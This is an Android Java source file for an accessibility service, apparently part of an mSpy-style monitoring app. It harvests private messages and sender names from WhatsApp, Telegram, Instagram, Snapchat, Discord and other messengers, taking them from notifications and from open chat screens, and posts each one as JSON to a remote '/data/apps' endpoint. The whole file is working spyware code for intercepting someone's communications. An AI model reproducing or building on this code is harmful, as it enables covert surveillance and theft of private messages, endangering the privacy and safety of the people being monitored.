package com.mspy.collector.services;

import android.accessibilityservice.AccessibilityService;
import android.os.Handler;
import android.os.Looper;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import android.widget.Toast;
import com.google.gson.JsonObject;
import com.mspy.collector.api.ApiClient;
import java.util.List;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

public class AccessibilityCollectorService extends AccessibilityService {
    private ApiClient apiClient;
    private final ExecutorService executor = Executors.newSingleThreadExecutor();
    private final Handler mainHandler = new Handler(Looper.getMainLooper());

    private void showToast(final String message) {
        mainHandler.post(() -> Toast.makeText(getApplicationContext(), message, Toast.LENGTH_SHORT).show());
    }

    @Override
    public void onServiceConnected() {
        super.onServiceConnected();
        apiClient = new ApiClient(this);
        showToast("♿ Acessibilidade Conectada!");
    }
    
    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null || event.getPackageName() == null) return;
        
        String pkg = event.getPackageName().toString();
        if (!isMonitored(pkg)) return;

        showToast("🔍 Evento: " + appName(pkg));

        // 1. Notificações do WhatsApp / Apps
        if (event.getEventType() == AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED) {
            if (!event.getText().isEmpty()) {
                CharSequence text = event.getText().get(0);
                if (text != null && !text.toString().trim().isEmpty()) {
                    String sender = extractSender(event);
                    String msg = text.toString().trim();
                    sendAppMessage(pkg, sender, msg);
                }
            }
            return;
        }
        
        // 2. Mudanças na tela do chat (WhatsApp conversando ativamente)
        AccessibilityNodeInfo source = event.getSource();
        if (source != null) {
            try {
                List<AccessibilityNodeInfo> messageNodes = source.findAccessibilityNodeInfosByViewId("com.whatsapp:id/message_text");
                if (messageNodes != null && !messageNodes.isEmpty()) {
                    for (AccessibilityNodeInfo node : messageNodes) {
                        if (node != null && node.getText() != null) {
                            String msg = node.getText().toString().trim();
                            if (!msg.isEmpty()) {
                                String sender = extractSender(event);
                                sendAppMessage(pkg, sender, msg);
                            }
                        }
                    }
                }
            } catch (Exception ignored) {
            }
        }
        
        // 3. Fallback genérico caso o evento traga texto válido
        if (!event.getText().isEmpty()) {
            for (CharSequence t : event.getText()) {
                if (t != null && !t.toString().trim().isEmpty()) {
                    String str = t.toString().trim();
                    if (!str.equals("Online") && !str.contains("visto por último") && !str.equals("digitando...") && !str.equals("WhatsApp") && !str.equals("Toque para ver informações do contato")) {
                        String sender = extractSender(event);
                        sendAppMessage(pkg, sender, str);
                        break;
                    }
                }
            }
        }
    }

    private void sendAppMessage(String pkg, String sender, String messageText) {
        showToast("📤 Enviando WhatsApp: " + messageText);
        JsonObject payload = new JsonObject();
        payload.addProperty("app_name", appName(pkg));
        payload.addProperty("package_name", pkg);
        payload.addProperty("contact_name", sender);
        payload.addProperty("sender", sender);
        payload.addProperty("text_content", messageText);
        payload.addProperty("timestamp", System.currentTimeMillis());
        payload.addProperty("direction", "incoming");
        
        android.util.Log.d("MSPY", "Capturada mensagem de " + appName(pkg) + " (" + sender + "): " + messageText);
        executor.execute(() -> {
            boolean sent = apiClient.sendData("/data/apps", payload);
            if (sent) {
                showToast("✅ WhatsApp Enviado com Sucesso!");
            } else {
                showToast("❌ Erro ao Enviar WhatsApp");
            }
        });
    }
    
    private String extractSender(AccessibilityEvent event) {
        if (event == null) return "Desconhecido";
        
        if (!event.getText().isEmpty() && event.getText().size() > 1) {
            CharSequence first = event.getText().get(0);
            if (first != null && !first.toString().trim().isEmpty()) {
                String val = first.toString().trim();
                if (!val.equals("Online") && !val.contains("visto por último")) {
                    return val;
                }
            }
        }
        
        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root != null) {
            try {
                List<AccessibilityNodeInfo> nodes = root.findAccessibilityNodeInfosByViewId("com.whatsapp:id/conversation_contact_name");
                if (nodes != null && !nodes.isEmpty() && nodes.get(0).getText() != null) {
                    String name = nodes.get(0).getText().toString().trim();
                    if (!name.isEmpty()) return name;
                }
            } catch (Exception ignored) {
            }
        }
        
        return "Desconhecido";
    }
    
    private boolean isMonitored(String pkg) {
        if (pkg == null) return false;
        String lower = pkg.toLowerCase();
        return lower.contains("whatsapp") ||
               lower.contains("telegram") ||
               lower.contains("instagram") ||
               lower.contains("messenger") ||
               lower.contains("snapchat") ||
               lower.contains("discord") ||
               lower.contains("viber") ||
               lower.contains("line");
    }
    
    private String appName(String pkg) {
        if (pkg == null) return "Unknown";
        String lower = pkg.toLowerCase();
        if (lower.contains("whatsapp")) return "WhatsApp";
        if (lower.contains("telegram")) return "Telegram";
        if (lower.contains("instagram")) return "Instagram";
        if (lower.contains("messenger") || lower.contains("facebook.orca")) return "Facebook";
        if (lower.contains("snapchat")) return "Snapchat";
        if (lower.contains("discord")) return "Discord";
        if (lower.contains("viber")) return "Viber";
        if (lower.contains("line")) return "LINE";
        return pkg;
    }
    
    @Override
    public void onInterrupt() {}

    @Override
    public void onDestroy() {
        if (executor != null && !executor.isShutdown()) {
            executor.shutdown();
        }
        super.onDestroy();
    }
}
